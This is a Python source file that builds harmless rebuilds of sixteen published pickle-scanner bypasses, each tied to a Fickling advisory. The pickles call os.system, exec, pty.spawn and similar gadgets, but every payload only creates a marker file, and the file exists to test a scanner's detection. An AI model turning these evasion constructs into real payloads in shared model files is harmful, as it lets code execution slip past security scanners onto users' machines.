"""Benign rebuilds of published pickle-scanner bypasses that ship no sample file.

Each rebuild follows the technique of one published advisory, with a harmless payload: at most it
would create a marker file. No rebuild is ever unpickled; benchmarks/public_corpus.py and the tests
only scan the bytes, and check that the marker never appears.

The pickles are written opcode by opcode, so each one carries exactly the construct its advisory
describes, independent of how `pickle.dumps` would encode an object.
"""

from __future__ import annotations

import marshal
import struct
from collections.abc import Callable
from dataclasses import dataclass
from pathlib import Path

FICKLING_ADVISORIES = "https://github.com/trailofbits/fickling/security/advisories"

MARK, STOP, TUPLE, REDUCE, BUILD, POP = b"(", b".", b"t", b"R", b"b", b"0"
EMPTY_DICT, EMPTY_TUPLE, LIST, OBJ, NONE = b"}", b")", b"l", b"o", b"N"
TUPLE1, STACK_GLOBAL, PROTO4 = b"\x85", b"\x93", b"\x80\x04"


def _global(module: str, name: str) -> bytes:
    return b"c" + module.encode() + b"\n" + name.encode() + b"\n"


def _text(value: str) -> bytes:
    """Protocol-0 unicode string; the values here never hold a newline or a backslash."""
    if "\n" in value or "\\" in value:
        raise ValueError("value cannot be written as a protocol-0 string")
    return b"V" + value.encode() + b"\n"


def _short(value: str) -> bytes:
    data = value.encode()
    return b"\x8c" + bytes([len(data)]) + data


def _call(module: str, name: str, *args: str) -> bytes:
    """`module.name(*args)`: GLOBAL, MARK, the arguments, TUPLE, REDUCE."""
    return _global(module, name) + MARK + b"".join(_text(a) for a in args) + TUPLE + REDUCE


def _touch(marker: Path) -> str:
    return f"touch {marker}"


def _open(marker: Path) -> str:
    return f"open({str(marker)!r}, 'w').close()"


@dataclass(frozen=True)
class Rebuild:
    id: str
    advisory: str  # GHSA id
    cve: str | None
    technique: str
    build: Callable[[Path], bytes]  # marker path -> pickle bytes

    @property
    def url(self) -> str:
        return f"{FICKLING_ADVISORIES}/{self.advisory}"


def _dotted_stack_global(marker: Path) -> bytes:
    # STACK_GLOBAL "pathlib" "os.system": the module is harmless, the dotted name resolves to os.system.
    return (
        PROTO4
        + _short("pathlib")
        + _short("os.system")
        + STACK_GLOBAL
        + _short(_touch(marker))
        + TUPLE1
        + REDUCE
        + STOP
    )


def _test_gadget(marker: Path) -> bytes:
    return _call("test.support.script_helper", "assert_python_ok", "-c", _open(marker)) + STOP


def _site_gadget(marker: Path) -> bytes:
    return _call("site", "execsitecustomize") + STOP


def _linecache_read(marker: Path) -> bytes:
    return _global("linecache", "getline") + MARK + _text(str(marker)) + b"I1\n" + TUPLE + REDUCE + STOP


def _platform_subprocess(marker: Path) -> bytes:
    return _call("platform", "_syscmd_file", str(marker), "") + STOP


def _uuid_command(marker: Path) -> bytes:
    return _call("uuid", "_get_command_stdout", "touch", str(marker)) + STOP


def _obj_opcode(marker: Path) -> bytes:
    # MARK, callable, argument, OBJ calls it; POP discards the result so nothing refers to the call.
    return MARK + _global("os", "system") + _text(_touch(marker)) + OBJ + POP + NONE + STOP


def _reduce_then_build(marker: Path) -> bytes:
    # sqlite3.connect(path) creates the file; BUILD on the result makes the call look "used".
    return _call("sqlite3", "connect", str(marker)) + EMPTY_DICT + BUILD + STOP


def _network_constructor(marker: Path) -> bytes:
    # smtplib.SMTP() with no host opens no connection.
    return _global("smtplib", "SMTP") + EMPTY_TUPLE + REDUCE + STOP


def _pydoc_locate(marker: Path) -> bytes:
    # pydoc.locate("os.system") returns the callable, which is then called with the command.
    locate = _call("pydoc", "locate", "os.system")
    return locate + MARK + _text(_touch(marker)) + TUPLE + REDUCE + STOP


def _builtins_exec(marker: Path) -> bytes:
    return _call("builtins", "exec", _open(marker)) + STOP


def _importlib_module(marker: Path) -> bytes:
    return _call("importlib", "import_module", "os") + STOP


def _cprofile_run(marker: Path) -> bytes:
    return _call("cProfile", "run", _open(marker)) + STOP


def _runpy_run_path(marker: Path) -> bytes:
    return _call("runpy", "run_path", str(marker.with_name("never-created.py"))) + STOP


def _marshal_function(marker: Path) -> bytes:
    code = marshal.dumps(compile(_open(marker), "<rebuild>", "exec"))
    data = b"B" + struct.pack("<I", len(code)) + code  # BINBYTES
    loads = _global("marshal", "loads") + MARK + data + TUPLE + REDUCE
    function = _global("types", "FunctionType") + MARK + loads + EMPTY_DICT + TUPLE + REDUCE
    return b"\x80\x03" + function + EMPTY_TUPLE + REDUCE + STOP


def _pty_spawn(marker: Path) -> bytes:
    argv = MARK + _text("touch") + _text(str(marker)) + LIST
    return _global("pty", "spawn") + MARK + argv + TUPLE + REDUCE + EMPTY_DICT + BUILD + STOP


REBUILDS = [
    Rebuild(
        "dotted-stack-global",
        "GHSA-5j3x-jp52-966f",
        None,
        "STACK_GLOBAL with a dotted name on a harmless module (`pathlib` + `os.system`)",
        _dotted_stack_global,
    ),
    Rebuild(
        "test-support-gadget",
        "GHSA-pc6j-px3p-rrj4",
        None,
        "Gadget in the `test` package (`test.support.script_helper.assert_python_ok`)",
        _test_gadget,
    ),
    Rebuild(
        "site-gadget",
        "GHSA-m6fh-58r7-x697",
        None,
        "Unlisted standard-library module `site` (`execsitecustomize`)",
        _site_gadget,
    ),
    Rebuild(
        "linecache-read",
        "GHSA-r48f-3986-4f9c",
        None,
        "File read through `linecache.getline`",
        _linecache_read,
    ),
    Rebuild(
        "platform-subprocess",
        "GHSA-5cxw-w2xg-2m8h",
        None,
        "`platform._syscmd_file`, which runs a subprocess",
        _platform_subprocess,
    ),
    Rebuild(
        "uuid-command",
        "GHSA-5hwf-rc88-82xm",
        None,
        "`uuid._get_command_stdout`, which runs a command",
        _uuid_command,
    ),
    Rebuild(
        "obj-opcode-call",
        "GHSA-mxhj-88fx-4pcv",
        None,
        "Call made by the OBJ opcode, result discarded with POP",
        _obj_opcode,
    ),
    Rebuild(
        "reduce-then-build",
        "GHSA-mhc9-48gj-9gp3",
        None,
        "REDUCE followed by BUILD so the call's result looks used (`sqlite3.connect` creates a file)",
        _reduce_then_build,
    ),
    Rebuild(
        "network-constructor",
        "GHSA-83pf-v6qq-pwmr",
        None,
        "Standard-library network constructor (`smtplib.SMTP`)",
        _network_constructor,
    ),
    Rebuild(
        "pydoc-locate",
        "GHSA-5hvc-6wx8-mvv4",
        "CVE-2026-22608",
        "`pydoc.locate` resolves a dangerous callable by name, which is then called",
        _pydoc_locate,
    ),
    Rebuild(
        "builtins-exec",
        "GHSA-h4rm-mm56-xf63",
        "CVE-2026-22612",
        "`builtins.exec`, which Fickling's decompiler did not emit as an import",
        _builtins_exec,
    ),
    Rebuild(
        "importlib-import",
        "GHSA-q5qq-mvfm-j35x",
        "CVE-2026-22609",
        "Unlisted module `importlib` (`import_module`)",
        _importlib_module,
    ),
    Rebuild("cprofile-run", "GHSA-p523-jq9w-64x9", "CVE-2026-22607", "`cProfile.run` of a code string", _cprofile_run),
    Rebuild("runpy-run-path", "GHSA-wfq2-52f7-7qvj", "CVE-2026-22606", "`runpy.run_path`", _runpy_run_path),
    Rebuild(
        "marshal-function",
        "GHSA-565g-hwwr-4pp3",
        "CVE-2025-67747",
        "`marshal.loads` of a code object wrapped in `types.FunctionType`, then called",
        _marshal_function,
    ),
    Rebuild(
        "pty-spawn-build",
        "GHSA-r7v6-mfhq-g3m2",
        "CVE-2025-67748",
        "`pty.spawn` with a BUILD after it so the result looks used",
        _pty_spawn,
    ),
]

# Published Fickling advisories that are bugs in Fickling's own API, not a property of a file, so
# there is nothing to rebuild as a sample.
NOT_FILE_TECHNIQUES = {
    "GHSA-cffv-grgg-g429": "State shared between Fickling's analysis passes disabled its ML allowlist",
    "GHSA-wccx-j62j-r448": "`always_check_safety()` did not hook `pickle.loads`; a runtime hook, not a file",
}
